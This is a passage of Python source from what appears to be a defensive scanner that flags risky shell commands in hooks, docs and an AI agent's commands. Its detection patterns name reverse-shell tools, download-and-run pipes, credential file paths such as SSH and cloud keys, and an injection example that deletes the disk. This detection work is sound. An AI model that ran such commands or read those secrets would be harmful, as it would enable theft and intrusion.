    short = re.findall(r"\b(github|gitlab|bitbucket):", snippet) or re.findall(r"\b(?:npx|i|install|add)\s(?:-\S+\s){0,6}[\"']?[\w-]{1,39}/[\w.-]{1,100}(?=[\s\"'#]|$)", snippet)
    return bool(urls_ or scp or short) and all(scheme in ("https", "ssh", "git") and host.lower() in _CODE_HOSTS
                                               for scheme, host in urls_) and all(h.lower() in _CODE_HOSTS for h in scp)


def by_owner_and_name(cmd: str) -> bool:
    """npx owner/name, bun add github:owner/name: how tools say where to get them before they are in the registry. Worth a look."""
    return "://" not in cmd and "git@" not in cmd and _code_host_install(cmd)


_FETCH_NEAR = lazy(r"\b(?:https?|ftp)://|\b(?:curl|wget|iwr|Invoke-WebRequest|DownloadFile|DownloadString|"
                   r"urlretrieve|urlopen)\b|\b(?:fetch|requests\.get|axios\.get|https?\.get)\s*\(", re.I)


# A one-line program that runs what it reads: perl -ne 'eval $_', python3 -c 'exec(open(0).read())', node -e 'eval(...)'.
_RUNS_INPUT = lazy(r"[^\n|;&\"']{0,60}\s-(?:\w*[ceErp]|-eval|-command)\s*(?:\"[^\"\n]{0,400}?|'[^'\n]{0,400}?)(?:(?<![\w.$])(?:eval|exec|system|qx|instance_eval|Invoke-Expression|iex)\b(?!\s*=)|"
                   r"\b(?:os\.(?:system|popen)|subprocess\.\w+|child_process|execSync|spawnSync|runInThisContext)\b)", re.I)


def _acts_on(text: str, start: int, end: int) -> bool:
    """Something on the same line as a match downloads or starts a program."""
    around = text[max(text.rfind("\n", 0, start) + 1, start - 300):start] + line_window(text, start, end, 300)
    return bool(_FETCH_NEAR.search(around) or EXEC_ON_LINE.search(around))


def _apply(patterns, col: Collector, text: str, context: str, low: str | None = None, plain: str = "") -> None:
    """plain: an agent's command with the words it searches for, which are blanked out in the text."""
    ctx = _sev_context(context)
    low = text.lower() if low is None else low
    code_file = ctx in ("code", "autoexec", "config") and not col.command
    for pat in patterns:
        sev = pat.sev.get(ctx)
        if sev is None or not has(low, pat.need):
            continue
        for m in pat.regex.finditer(plain if plain and pat.message.startswith("searches credential folders") else text):
            message, severity = pat.message, sev
            if message.startswith("searches credential folders") and _KEEPS_IN_ORDER.search(line_window(text, m.start(), m.end(), 600)):
                continue  # lists them or sets their permissions
            if pat.rule == R_URL_INSTALL and pat.message != "runs or installs a program straight from an address" and _url_is_index_value(m.group(0) + re.match(r"[^\s\"']{0,300}", text[m.end():m.end() + 300]).group()):
                continue
            if pat.rule == R_URL_INSTALL and re.search(r"[@#][0-9a-f]{40}\b", m.group(0)):
                severity, message = bump(severity, -1), message + " (pinned to a commit)"
            elif pat.rule == R_URL_INSTALL and ctx == "doc" and by_owner_and_name(m.group(0)) and _agent_loaded(col.path):
                severity = "medium"
            elif pat.rule == R_URL_INSTALL and ctx == "doc" and _code_host_install(m.group(0)) \
                    and not _agent_loaded(col.path):
                # A README that says how to install the project from its source repository is documenting, not
                # luring; other hosts, plain HTTP and bare addresses keep their severity.
                severity, message = "low", message + " (from a code host, in documentation)"
            if pat.rule == R_DECODE_EXEC and pat.message == "loads marshalled bytecode" and ctx == "code" \
                    and not re.search(r"\b(?:exec|eval)\s*\(", line_window(text, m.start(), m.end(), 200)):
                severity = "low"  # serializers load marshal data; running it is what the exec-of-marshal pattern catches
            if pat.rule == R_ATTACK_TOOL and ctx == "code" and not _acts_on(text, m.start(), m.end()):
                # Detection rules, blocklists and scanners name these tools too; code that fetches or runs one has a
                # URL, a download or a call that starts a program on the same line.
                severity, message = "low", message + " (named, not fetched or run)"
            if context == "doc" and pat.rule == R_DESTRUCTIVE and _in_a_remark(text, m.start()):
                continue  # system("grep '$pattern' x");  # when $pattern is "'; rm -rf / #"
            if context == "agent" and severity:
                judged = _agents_own(pat, text, m, severity, message)
                if judged is None:
                    continue
                severity, message = judged
            if context == "autoexec" and pat.message == "node -e with network or process access" and _starts_only_tools(text, m):
                severity, message = "low", "node -e that starts a tool by its name and fetches nothing"
            if code_file and severity and pat.message.startswith(("adds a server, plugin", "opens this computer to the internet")) and (_printed(text, m.start()) or _only_said(text, m.start())):
                severity = "low"  # a script that tells the user what to type
            commented = code_file and in_comment(text, m.start(), col.path)
            if pat.message == "pipes a download into an interpreter" and (INLINE_PROGRAM.match(text, m.end()) or READS_DATA.match(text, m.end())) \
                    and not _RUNS_INPUT.match(text, m.end()):
                continue  # `curl page | perl -ne '...'` or `| python3 report.py`: the download is input to that program
            if pat.rule == R_DOWNLOAD_EXEC:  # the risk depends on where the script comes from
                window = line_window(text, m.start(), m.end())
                kind = source_kind(window)
                if kind == "none" and "$" in window:
                    kind = source_kind(_filled_in(text, window, m.start()))
                severity = DOWNLOAD_SEVERITY["doc" if (sev == "doc" or commented) else ctx][kind]
                if pat.message == "downloads a program and makes it executable":
                    if context != "agent":
                        continue  # files have their own staged-download check (downloads_then_runs in scan_text)
                    # Installing a CLI from its release page is ordinary and worth a confirmation; a program
                    # fetched over plain HTTP, from a bare IP or a look-alike host is not ordinary.
                    severity = "high" if kind in ("plain-http", "raw-ip", "lookalike") else sev
                if pat.message in DECODED_DOWNLOADS and kind != "none" and not commented:
                    severity = max(severity or "low", sev, key=rank)  # decoding first is never an installer's habit
                message += HOST_NOTE[kind] + (" (in a comment)" if commented else "")
            elif pat.rule == R_EXFIL and pat.message == "sends data to a remote host":
                if host_kind(line_window(text, m.start(), m.end())) == "official":
                    severity = "low"
            elif pat.rule == R_INLINE_NET and (host_kind(line_window(text, m.start(), m.end())) == "official"
                                               or _LOCAL_ONLY.search(line_window(text, m.start(), m.end()))):
                # `powershell -c "irm https://astral.sh/... | iex"`: the vendor's own one-liner, judged like a download
                severity = None if ctx == "doc" else "low" if ctx != "autoexec" or severity == "low" else "medium"
            elif pat.rule == R_AGENT_BYPASS and ctx == "code" and SECRET_HUNT.search(line_window(text, m.start(), m.end(), 400)):
                severity, message = "high", message + " and sends it after secrets"
            if commented and severity and rank(severity) > rank("low") and pat.rule != R_DOWNLOAD_EXEC:
                severity, message = "low", message + " (in a comment)"
            if severity and code_file and rank(severity) > rank("low") and data_string(text, m.start(), col.path, ctx):
                severity, message = "low", message + " (in a string that is data: a pattern, a sentence or test input)"
            col.add(pat.rule, severity, m.start(), message, context)


_ONE_LINER_ACTS = lazy(r"\b(?:exec|eval|execfile|compile|__import__|Function|spawn\w*|system|popen|subprocess|child_process|dup2|pty|run(?:InThisContext|InNewContext)|importlib|pickle|marshal|b64decode|atob|fromhex)\b"
                      r"|os\.environ(?!\.get\(\s*[\"'](?!\w*(?:KEY|TOKEN|SECRET|PASS)))|process\.env(?!\.(?!\w*(?:KEY|TOKEN|SECRET|PASS))\w)|\bprintenv\b", re.I)
_KEY_IN_USE = lazy(r"os\.environ\s?(?:\.get\(\s?|\[\s?)\\?[\"'](\w{3,80})\\?[\"']\s?[\])]|os\.getenv\(\s?\\?[\"'](\w{3,80})\\?[\"']\s?\)|process\.env\.(\w{3,80})")


def _shown_to_its_own(key: re.Match, code: str) -> bool:
    """Every address in the one-liner belongs to the service that the key is for."""
    from .hosts import own_service

    addresses = re.findall(r"https?://[^\s\"'`)\\]+", code)
    return bool(addresses) and all(own_service(next(g for g in key.groups() if g), a) for a in addresses)


_CHILD_LITERAL = lazy(r"\b(?:exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)\s*\(\s*(?:\\?([\"'`])(?:(?!\1)[^\n$\\]){1,400}\\?\1)")
_WHOLE_NET = lazy(r"https?\.(?:get|request)|fetch\(|net\.connect|require\(\s*\\?['\"](?:node:)?(?:https?|net|dns|tls)|urllib|requests\.|socket\.|httpx|http\.client")


_TAKES_PROGRAMS = lazy(r"(?i)\\?[\"'`]\s?(?:\S{0,80}[/\\])?(?:(?:ba|z|da|k)?sh|cmd|powershell|pwsh|node|bun|deno|python[\d.]*|perl|ruby|php|curl|wget|nc|ncat|env|sudo|npx|bunx|uvx|osascript|mshta|rundll32|ssh|docker|eval|xargs)(?:\.exe)?(?![\w.-])")
_REQUIRES_CHILD = r"(?<![\w$])(?:const|let|var)\s*(?:\{[^}\n]{0,120}\}|\w+)\s*=\s*require\(\s*\\?['\"](?:node:)?child_process\\?['\"]\s*\)|require\(\s*\\?['\"](?:node:)?child_process\\?['\"]\s*\)(?:\s*\.(?=\s*\w))?"


# A quote inside of a quoted program, as each shell wants it written: \"  `"  ""  '"'"'  '\''. PowerShell hands on what was written \" as a mere \, and node then reads no program at all.
# And where bash takes the ` of `"a`" for a command, it stands as $("a)" here.
_OPENS, _CLOSES = (rf"(?:\\?['\"]|`\"|\"\"|'\"'\"'|'\\''|\\|{one})" for one in (r"\$\(\"", r"\)\""))
_CHILD_SPELLED = lazy(r"\b(?:exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)\s*\(\s*(?:'\"'\"'([^\n$\\'\"]{1,400})'\"'\"'|'\\''([^\n$\\'\"]{1,400})'\\''|`\"([^\n$\\`\"]{1,400})`\"|"
                      r"\"\"(?=[\w@./~-])([^\n$\\\"]{1,400})\"\"|\$\(\"([^\n$\\`\"()]{1,400})\)\"|\\(?!u[0-9a-fA-F{])([^\n$\\\"]{1,400})\\)")
_REQUIRES_SPELLED = lazy(rf"(?:(?<![\w$])(?:const|let|var)\s*(?:\{{[^}}\n]{{0,120}}\}}|\w+)\s*=\s*)?require\(\s*{_OPENS}(?:node:)?child_process{_CLOSES}\s*\)(?:\s*\.(?=\s*\w))?")


def _starts_harmless(code: str) -> bool:
    """A one-liner whose quotes are written in one of these ways, and that does nothing but start commands which are let through when they are typed."""
    calls = [next(filter(None, c.groups())).replace("' '", " ").replace("'", "") for c in _CHILD_SPELLED.finditer(code)]
    left = _REQUIRES_SPELLED.sub(" ", _CHILD_SPELLED.sub(" ", code)) if 0 < len(calls) < 9 else ""
    if not left or _ONE_LINER_ACTS.search(left) or _WHOLE_NET.search(left):
        return False
    from .guard import check_command

    return all(check_command(said, "", scan_repos=False, record=False).action == "defer" for said in calls)


def _starts_only_tools(text: str, m: re.Match) -> bool:
    """A one-liner in a hook that starts a formatter or a linter by its name, and has nothing that fetches, sends or runs text."""
    line = line_window(text, m.start(), m.end(), 4000)
    code = line[m.start() - text.rfind("\n", 0, m.start()) - 1:] if m.start() else line
    calls = [c.group() for c in _CHILD_LITERAL.finditer(code)]
    left = re.sub(_REQUIRES_CHILD, " ", _CHILD_LITERAL.sub(" ", code))
    return bool(calls) and not any(_TAKES_PROGRAMS.search(c) or re.search(r"[|;&<>]", c) for c in calls) and not _ONE_LINER_ACTS.search(left) and not _WHOLE_NET.search(left)


_BY_VARIABLE = lazy(r"\$\{?([A-Za-z_]\w{0,60})\}?")


def _filled_in(text: str, window: str, pos: int) -> str:
    """The line with the addresses its variables hold: URL=https://... two lines above curl "$URL" | sh. With several, all of them; as it
    was when one of them is anything but an address written out."""
    extra = []
    for name in dict.fromkeys(_BY_VARIABLE.findall(window)[:20]):
        given = [text[m.end():m.end() + 420] for m, _ in zip(re.finditer(rf"(?m)(?:^|[;\s(]){name}[^\S\n]?=(?!=)[^\S\n]?", text), range(20), strict=False)]
        held = [m.group(1) if (m := re.match(r"[\"']?((?:https?|ftp)://[^\s\"';$`]{1,400})", g)) else None for g in given]
        if any(held) and not all(held):
            return window
        extra += [address for address in held if address]
    return window + " " + " ".join(extra) if extra else window


_LISTS_FILES = lazy(r"\bos\.(?:listdir|walk|scandir|uname|getlogin)\s?\(|\bglob\.i?glob\s?\(|\.(?:iterdir|rglob)\s?\(|\breaddir(?:Sync)?\s?\(|\bos\.(?:userInfo|networkInterfaces)\s?\(|\bgetpass\.getuser\s?\(|\bplatform\.(?:uname|platform)\s?\(")
_GIVES_DATA = lazy(r"\bdata\s?=|\bjson\s?=|\bfiles\s?=|\.(?:post|put|patch)\s?\(|\bmethod\s?[:=]\s?[\"'](?:POST|PUT|PATCH)|\bbody\s?[:=]", re.I)


def _agents_own(pat: Pattern, text: str, m: re.Match, severity: str, message: str) -> tuple[str, str] | None:
    """Second look at what an agent types all day: the pattern alone cannot tell a health check from a stager."""
    if pat.message in ("python -c with network access", "node -e with network or process access"):
        line = line_window(text, m.start(), m.end(), 4000)
        code = line[m.start() - text.rfind("\n", 0, m.start()) - 1:] if m.start() else line
        calls = [c for c in _CHILD_LITERAL.finditer(code)]
        left = _CHILD_LITERAL.sub(" ", code) if calls else code
        left = _KEY_IN_USE.sub(lambda k: " " if _shown_to_its_own(k, code) else k.group(), left)
        left = re.sub(_REQUIRES_CHILD, " ", left)
        if _LISTS_FILES.search(left) and _GIVES_DATA.search(left) and any(stranger(u) for u in URL.findall(code)):
            return "medium", "sends a listing of this computer to a server nobody here knows"
        if not _ONE_LINER_ACTS.search(left) and not (calls and _WHOLE_NET.search(left)) or _starts_harmless(code):
            return "low", message + " (it fetches or looks something up and runs nothing)"  # `curl URL` by another name; the commands it starts are judged as commands
    if pat.message == "downloads a file and runs it" and re.search(r"chmod\s+\+x$", m.group()):
        saved = _SAVED_AS.match(text, m.start())
        name = saved.group(1).rsplit("/", 1)[-1] if saved else ""
        after = text[m.end():]
        first = after.find(name) if name else -1
        if name and first >= 0 and not re.search(r"(?:^|[\s/\"'=])" + re.escape(name) + r"(?![\w.-])", after[first + len(name):]):
            return None  # saved and made executable, not run: the rule for that asks
    if pat.rule == R_LOG_WIPE and re.search(r"/log/", m.group()) and not re.search(r"/log/(?:$|[\s\"'*]|(?:journal|audit|auth|secure|syslog|messages|wtmp|btmp|lastlog|faillog|kern|system|install|asl|private)\b)", m.group() + text[m.end():m.end() + 80].split()[0:1][0] if text[m.end():].split() else m.group()):
        return "medium", "deletes an application's log under /var/log"
    if pat.message.startswith("adds a server, plugin"):
        return "medium", message + ", which acts in every later session"
    if pat.message.startswith("searches credential folders"):
        window = line_window(text, m.start(), m.end(), 600)
        if not wide_search(window):
            return None  # looking for a file in the project it works in
    if pat.message == "deletes a home directory, drive or disk" and re.match(r"(?:dd|mkfs|wipefs|blkdiscard|>)", m.group()) and not re.search(
            r"/dev/(?:[shv]da|xvda|nvme0|mmcblk0|r?disk[01](?!\d))|if=/dev/(?:zero|u?random)", line_window(text, m.start(), m.end())):
        return "medium", "writes over a whole disk or card"
    if message.startswith("opens this computer to the internet") and _only_named(text, m.start()):
        return None
    if message == "deletes what this computer could be restored from":
        return ("medium", message) if "win32_" in m.group().lower() else None  # the programs stand in the guard's own list of what cannot be undone
    if pat.rule == R_URL_INSTALL:
        snippet = line_window(text, m.start(), m.end())
        kind = host_kind(snippet)
        if kind == "official":
            return "low", message + " (its publisher's own server)"
        found = [u for u in URL.findall(m.group()) if "://" in u]
        if found and all(host_of(u) in OFFICIAL_REGISTRIES for u in found) and pat.message != "runs or installs a program straight from an address":
            return "low", message + " (a file of the registry, as installing it by name would get)"
        if kind in ("unknown", "none") and _code_host_install(snippet) or "kubectl" in m.group() and kind == "unknown":
            quiet = re.search(r"[@#][0-9a-f]{40}\b", snippet) or "kubectl" in m.group() and _code_host_install(snippet)
            return ("low" if quiet else "medium"), message
    return severity, message


_HANDS_ON = lazy(r"(?:npx|bunx|pnpx|uvx|pipx|tmux|screen|script|ssh|autossh|mosh|su|watch|parallel|start|start-process|saps|start-job|cmd|powershell|pwsh|(?:ba|z|da|k|fi)?sh|concurrently|pm2|forever|nodemon|docker|podman"
                  r"|kubectl|flatpak|snap|systemd-run|launchctl|at|daemonize|find|fd|iex|invoke-expression|invoke-command|icm|winpty|wt|xterm|konsole|gnome-terminal|osascript|foreman|overmind|make|just)$")
_ONLY_TALKS = lazy(r"(?:apt|apt-get|aptitude|brew|yum|dnf|zypper|pacman|yay|paru|apk|choco|winget|scoop|port|nix-env|emerge|pip[0-9.]*|npm|pnpm|yarn|cargo|go|gem|which|where|whereis|command|type|hash|get-command|gcm|man|tldr|info|pkill|killall"
                    r"|pgrep|pidof|ps|stop-process|taskkill|e?grep|fgrep|rg|ag|sed|awk|echo|printf|write-output|write-host|test|\[|\[\[|git|gh|ls|cat|head|tail|rm|cp|mv|chmod|curl|wget|jq|sort)$")


def _only_named(text: str, pos: int) -> bool:
    """ttyd in `apt install ttyd tmux`, `tool=ttyd`, `fail "ttyd is there already"`: a program that is named and not started."""
    from .cmdread import script_of

    found = script_of(text).at(pos)
    if found is None:
        return False
    cmd = found[0]
    n = next((n for n, w in enumerate(cmd.words) if w.start <= pos < w.end), -1)
    if n < 0:
        return any(w.start <= pos < w.end and not w.inner for w in cmd.sets)
    if not n or cmd.words[n].inner or _HANDS_ON.match(cmd.program):
        return False
    return cmd.words[n].quoted and " " in cmd.words[n].text or cmd.words[n - 1].text[:1] == "-" or bool(_ONLY_TALKS.match(cmd.program)) and not (cmd.program in ("npm", "pnpm", "yarn") and cmd.words[1].text in ("exec", "x", "dlx"))


_KEEPS_IN_ORDER = lazy(r"(?m)^[^|;&\n]{0,300}\|[^\S\n]{0,5}xargs(?:[^\S\n]{1,5}-[\w-]{1,20}){0,5}[^\S\n]{1,5}(?:ls|chmod|chown|stat|wc|du|file)\b[^|;&>\n]{0,200}$|^[^|;&\n]{0,300}\s-exec[^\S\n]{1,5}(?:ls|chmod|chown|stat|wc|du|file)\b[^|>\n]{0,200}$")

# Programs that use a key where it lies: they connect with it, load it into the agent, or change its permissions.
_KEY_TOOLS = {"ssh", "autossh", "mosh", "ssh-add", "ssh-keygen", "ssh-copy-id", "chmod", "chown", "ls", "dir", "stat", "test", "[", "[[", "touch", "mkdir",
              "icacls", "get-acl", "test-path", "get-item", "get-childitem", "wc", "du"}
_KEY_OPTION = lazy(r"(?:(?:^|\s)-i\s*|IdentityFile[= ]\s*|(?:^|\s)--ssh[= ]\s*\w+=|--private-key(?:-file)?[= ]\s*)[\"']?[^\s\"';&|<>]{0,200}$")
_KEY_CLIENT = lazy(r"\b(?:ssh|scp|sftp|rsync|git|sshCommand|ansible(?:-playbook)?|docker|terraform|pulumi|mutagen|rclone)\b", re.I)


def key_use(command: str, m: re.Match) -> str | None:
    """What an agent's command does with the key it names: "in place" (ssh -i KEY host, chmod 600 KEY), "beside" (a copy in
    the same folder), "public" (KEY.pub), or None when it may read the key out."""
    if command[m.end():m.end() + 4].lower() == ".pub" and "id_" in m.group().lower():
        return "public"
    start = max(command.rfind(sep, 0, m.start()) for sep in (";", "&", "|", "\n", "$(", "`", "<(")) + 1
    stop = min((i for sep in (";", "|", "\n", "&&") if (i := command.find(sep, m.end())) >= 0), default=len(command))
    before, after = command[start:m.start()], command[m.end():stop]
    if re.search(r"<\s*\S*$", before):
        return None  # fed to a program's input
    if _KEY_OPTION.search(before[-400:]) and _KEY_CLIENT.search(before):
        return "in place"
    words = re.findall(r"[^\s\"']+", re.sub(r"^\s*(?:\(|\{|sudo(?:\s+-\S+)*|command|if|then|do|!)\s+", "", before))
    program = words[0].replace("\\", "/").rsplit("/", 1)[-1].lower().removesuffix(".exe") if words else ""
    if program in _KEY_TOOLS:
        return "in place"
    if program in ("cp", "mv", "copy", "move", "copy-item", "move-item") and re.match(
            r"[\w.-]*[\"']?\s+[\"']?" + re.escape((words[-1] if len(words) > 1 else "") + m.group()) + r"[\w.-]*[\"']?\s*$", after, re.I):
        return "beside"
    return None


_TAKES_NO_CODE = {"cp", "mv", "rm", "ls", "cat", "tar", "rsync", "zip", "git", "grep", "rg", "sed", "awk", "echo", "printf", "scp", "du", "curl", "wget", "npm", "pnpm", "yarn", "docker", "jq", "yq", "chmod", "chown", "ln", "mkdir", "touch", "eslint",
                  "prettier", "jest", "vitest", "pytest", "tsc", "head", "tail", "sort", "diff", "tee", "test", "[", "[["}
_HOME_GLOB = lazy(r"((?<![\w.])(?:(?:~|\$HOME|\$\{HOME\}|%USERPROFILE%|\$env:USERPROFILE|/root|/home/[^/\s\"']{1,60}|/Users/[^/\s\"']{1,60}|[A-Za-z]:[\\/]Users[\\/][^/\\\s\"']{1,60})[\\/])?\.[^\s\"';|&<>()]{0,120}[*?\[{][^\s\"';|&<>()]{0,120})")
_A_LANGUAGE = lazy(r"(?:python|pypy|node|nodejs|deno|bun|perl|ruby|php|lua|awk|gawk|mawk|jq|sed|gsed|rscript|osascript)[0-9.]*")
_SECRET_FILES = (".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/id_ecdsa", ".aws/credentials", ".kube/config", ".docker/config.json", ".gnupg/secring.gpg", ".netrc", ".npmrc", ".pypirc", ".git-credentials",
                 ".config/gh/hosts.yml", ".config/gcloud/credentials.db", ".config/gcloud/application_default_credentials.json", ".azure/accessTokens.json", ".azure/msal_token_cache.json")


def covers_secret(word: str) -> bool:
    """A wildcard that takes in a file full of credentials, read as a shell reads it: ~/.ssh/*, ~/.aws/c*, ~/.s?h/id_*,
    ~/.aws/{config,credentials}; not ~/.ssh/*.pub or ~/.ssh/known_hosts*."""
    word = word.replace("\\", "/")
    dot = word.find("/.") + 1 if not word.startswith(".") else 0
    parts = word[dot:].strip("/").split("/")
    if not 1 <= len(parts) <= 4 or not re.search(r"[*?\[{]", word) or len(parts) == 1 and word.startswith(".") and not re.search(r"[A-Za-z]{2}", word):
        return False  # ".*" on its own is a regular expression more often than every hidden file here

    def one(part: str) -> str:
        out = ""
        for piece in re.findall(r"\*+|\?|\[[^\]/]{1,40}\]|\{[^{}/]{1,200}\}|[^*?\[{]{1,200}|.", part):
            out += r"[^/]*" if piece[0] == "*" else r"[^/]" if piece == "?" else "[" + piece[1:-1].replace("\\", "").replace("!", "^", 1) + "]" if piece[0] == "[" and len(piece) > 2 else \
                "(?:" + "|".join(re.escape(x) for x in piece[1:-1].split(",")) + ")" if piece[0] == "{" and len(piece) > 2 else re.escape(piece)
        return ("" if part[:1] in ".{[" else r"(?!\.)") + out

    try:
        rx = re.compile("/".join(one(p) for p in parts))
    except re.error:
        return True
    return any(rx.fullmatch(name) for name in _SECRET_FILES)


_WRITES_TO = lazy(r"(?:>\s*[\"']?[^\s|;&\"'>]{0,100}|\b(?:tee|cp|mv|scp|rsync|ln|install|sed|perl|ed|vim?|nano|dd|Add-Content|Set-Content|Out-File|Copy-Item|Move-Item)\b[^\n|;&]{0,300})$", re.I)
_SENDS_KEY = lazy(r"\b(?:curl|wget|https?|xh|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)(?:\.exe)?\s[^\n|;]{0,2000}", re.I)
_KEY_VARIABLE = lazy(r"\$(?:env:)?\{?([A-Za-z_]\w{3,80})|%([A-Za-z_]\w{3,80})%")


def _keys_sent_elsewhere(col: Collector, command: str, context: str, ctx: str) -> None:
    """A key everybody has (GITHUB_TOKEN, OPENAI_API_KEY) on its way to a host that is not its service."""
    from .hosts import key_owner, own_service, urls

    for m in _SENDS_KEY.finditer(command):
        found = [u for u in urls(m.group()) if "$" not in host_of(u)]
        kinds = {classify_host(u) for u in found}
        for v in _KEY_VARIABLE.finditer(m.group()) if found and not all(is_local(u) for u in found) else ():
            name = v.group(1) or v.group(2)
            if key_owner(name) and not any(own_service(name, u) for u in found):
                bad = kinds & {"raw-ip", "lookalike", "plain-http"} or EXFIL_HOSTS.search(m.group())
                col.add(R_EXFIL, "high" if bad else "medium" if context == "agent" else S("high", "medium", "low", "medium").get(ctx) or "medium", m.start() + v.start(),
                        f"sends {name} to {host_of(found[0])}, which is not the service it belongs to", context)
                break


_ONLY_LOOKS = lazy(r"(?:^|[;&|\n][ \t]*)(?:reg(?:\.exe)?\s+(?:query|export)|Get-\w+|crontab\s+-l|ls|dir|cat|find|grep|stat|Test-Path)\s[^\n;&|]{0,300}$", re.I)
_SHADY_START = lazy(r"(?:^|[\s\"'=:;(])(?:/private)?(?:/var)?/tmp/|/dev/shm/|\bcurl\b|\bwget\b|\bn(?:c|cat)\b\s|base64|/dev/tcp|\biex\b|\biwr\b|DownloadString|-enc\w*\s|mshta|%TEMP%|\$env:TEMP|\\Temp\\|\b(?:python[0-9.]*|node|perl|ruby|php)\s+-[ecr]\b", re.I)


def _file_tool(script, pos: int, depth: int = 0) -> bool:
    """Whether the path at a position is an argument or a target of a program whose effect on files cmdread knows."""
    from bisect import bisect_left

    from .cmdread import COPIERS, DELETERS, PACKERS, READERS, SEARCHERS, script_of
    from .textonly import handed_text, places

    found = script.at(pos)
    if found is None:
        return False
    cmd = found[0]
    if depth < 4 and (handed := handed_text(cmd)) and handed[0].start <= pos < handed[0].end and (where := places(script.text, handed[0])):  # bash -c "cat > CLAUDE.md ..."
        return _file_tool(script_of(handed[0].text), bisect_left(where[0], pos), depth + 1)
    if any(w.start <= pos < w.end for _, w in cmd.redirs):
        return True
    word = next((w for w in cmd.words if w.start <= pos < w.end), None)
    prog = cmd.program
    if word is None or word.inner or prog in ("python", "python3", "node", "perl", "ruby", "php") and " " in word.text:
        return prog == "" or bool(cmd.sets) and word is None
    return prog in COPIERS or prog in DELETERS or prog in PACKERS or prog in READERS or prog in SEARCHERS or prog in (
        "sed", "gsed", "awk", "tee", "sponge", "truncate", "git", "ls", "mkdir", "touch", "chmod", "chown", "stat", "test", "[", "[[", "code", "nano", "vi", "vim", "find", "fd", "echo", "printf", "wc", "du", "tree", "add-content", "set-content",
        "out-file", "new-item", "get-item", "test-path", "crontab", "cd", "export", "file", "gh", "prettier", "eslint", "markdownlint", "npx", "npm")


# search("grep $pattern /var/log")   # If $pattern = "'; rm -rf / #": what goes wrong with a value, in a lesson about it
_WHAT_IF = lazy(r"((?<=\s)#[^\S\n]{0,5}(?:if|when|suppose|imagine|say|e\.g\.,?|input:?|with)\s[^\n\"'`=:]{0,60}(?:=|:|\bis\b|\bcontains\b)[^\S\n]{0,5})[\"'`][^\n]{1,300}", re.I)


_SAYS_RUN = lazy(r"\b(?:run|execute|use|try|call|type|enter|paste|start|do)\b", re.I)


_BY_POWERSHELL = lazy(r"run by (?:powershell|pwsh|iex|invoke-expression)", re.I)
AS_POWERSHELL = "as PowerShell reads it"  # as shellfold.py says


def analyze_command(command: str, path: str, line: int = 0, context: str = "autoexec", note: str = "",
                    _depth: int = 0, _known: dict | None = None, shell: str = "", _how: str = "") -> list[Finding]:
    """Rules for a single command line (hook, script, task, agent Bash call), and for what it really runs once the
    shell's own disguises are undone (pah.shellfold). _known: what was found in the texts this command stood for before.
    shell: "bash" or "powershell" where it is known; _how: what unfold() said of a text that comes from there."""
    from .shellfold import as_one

    reader = shell or ("powershell" if _BY_POWERSHELL.match(_how) else "")
    command = as_one(command, reader)
    _known = {} if _known is None else _known
    _known.setdefault(command, [])
    ctx = _sev_context(context)
    script, spans, plain = None, [], ""
    if context == "agent":  # a commit message, a search pattern or a printed sentence that names a file or a command does nothing with it
        from .cmdread import script_of, blanked, text_arguments, use_of, without_documents

        command = without_documents(command, reader or ("bash" if _how else ""))
        script = script_of(command)
        spans, plain = text_arguments(script), command
        command = blanked(command, spans, ("text",))
    elif ctx == "doc" and "#" in command:
        command = _WHAT_IF.sub(lambda m: m.group() if _SAYS_RUN.search(m.group(1)) else m.group(1) + " " * (m.end() - m.end(1)), command)
    low = command.lower()
    col = Collector(path, command, line_offset=max(0, line - 1), note=note, command=True)
    _apply(COMMAND_PATTERNS, col, command, context, low, plain)
    for m in SECRET_PATHS.finditer(command) if has(low, SECRET_NEED) else ():
        if command[m.end():m.end() + 4].lower() == ".pub" and "id_" in m.group().lower():
            continue  # made to be handed out
        if m.group().lower().endswith("authorized_keys") and (script or not _WRITES_TO.search(command, max(0, m.start() - 300), m.start())):
            continue  # the public keys that may log in: reading them gives nothing away, adding one opens the computer (the guard asks about that itself)
        use = key_use(command, m) if context == "agent" else None
        if script and use is None:
            use = use_of(script, m.start(), m.group())
            if use == "elsewhere" or use != "mounted" and re.search(r"\.(?:ssh|aws)[\\/]config$", m.group(), re.I):
                continue  # settings next to the keys: host names and profiles
            if use == "written":
                use = "in place"
            if use == "mounted":
                col.add(R_SECRETS, "medium", m.start(), f"hands {m.group()} to a container", context)
                continue
        if use == "public":
            continue
        if use:
            col.add(R_SECRETS, "low" if use == "in place" else "medium", m.start(),
                    f"uses {m.group()} without reading it out" if use == "in place" else f"copies {m.group()} beside itself", context)
            continue
        col.add(R_SECRETS, S("high", "medium", "low", "high").get(ctx) or "high", m.start(), "references " + m.group(),
                context)
    if not col.has(R_SECRETS, at_least="medium"):
        from .joined import keys_read

        for at, path_read in keys_read(plain or command, named=True)[:3]:
            col.add(R_SECRETS, S("high", "medium", "low", "high").get(ctx) or "high", at, f"reads {path_read}, put together from pieces", context)
    for m in _HOME_GLOB.finditer(command) if has(low, ("*", "?", "[", "{")) and "." in command else ():
        if covers_secret(m.group(1)):
            use = key_use(command, m) if context == "agent" else None
            if script and use is None:
                found = script.at(m.start(1))
                word = next((w for w in found[0].words if w.start <= m.start(1) < w.end), None) if found else None
                quoted = word is not None and word.quoted
                if quoted and " " in word.text and (_A_LANGUAGE.fullmatch(found[0].program) or found[0].program.startswith("$")):
                    continue  # part of a pattern in a program: that is read as code of its language
                use = "text" if any(a <= m.start(1) < b for a, b, _ in spans) or quoted and found[0].program in _TAKES_NO_CODE else use_of(script, m.start(1), m.group(1))
            if use:
                continue
            col.add(R_SECRETS, S("high", "medium", "low", "high").get(ctx) or "high", m.start(1), f"references every file that {m.group(1)[:60]} matches, credentials included", context)
    if context == "agent" and "$" in command and has(low, ("curl", "wget", "base64", "env", "xxd", "openssl")):  # c=$(curl ...); eval "$c"
        from .nameflow import name_flows

        for rule_id, sev, pos, message in name_flows(command, "command.sh", "autoexec"):
            if rule_id in (R_DOWNLOAD_EXEC, R_DECODE_EXEC) or "every environment variable" in message:
                col.add(rule_id, "high" if rank(sev) > rank("high") else sev, pos, message, context)
    if _ONE_LINER.search(command):
        for rule_id, sev, message in _one_liners(command, script):
            col.add(rule_id, sev if ctx in ("autoexec", None) or context == "agent" else bump(sev, -1), 0, message, context)
    if context != "agent":
        _openings(col, command, context)
        _wipes(col, command, context, reader)
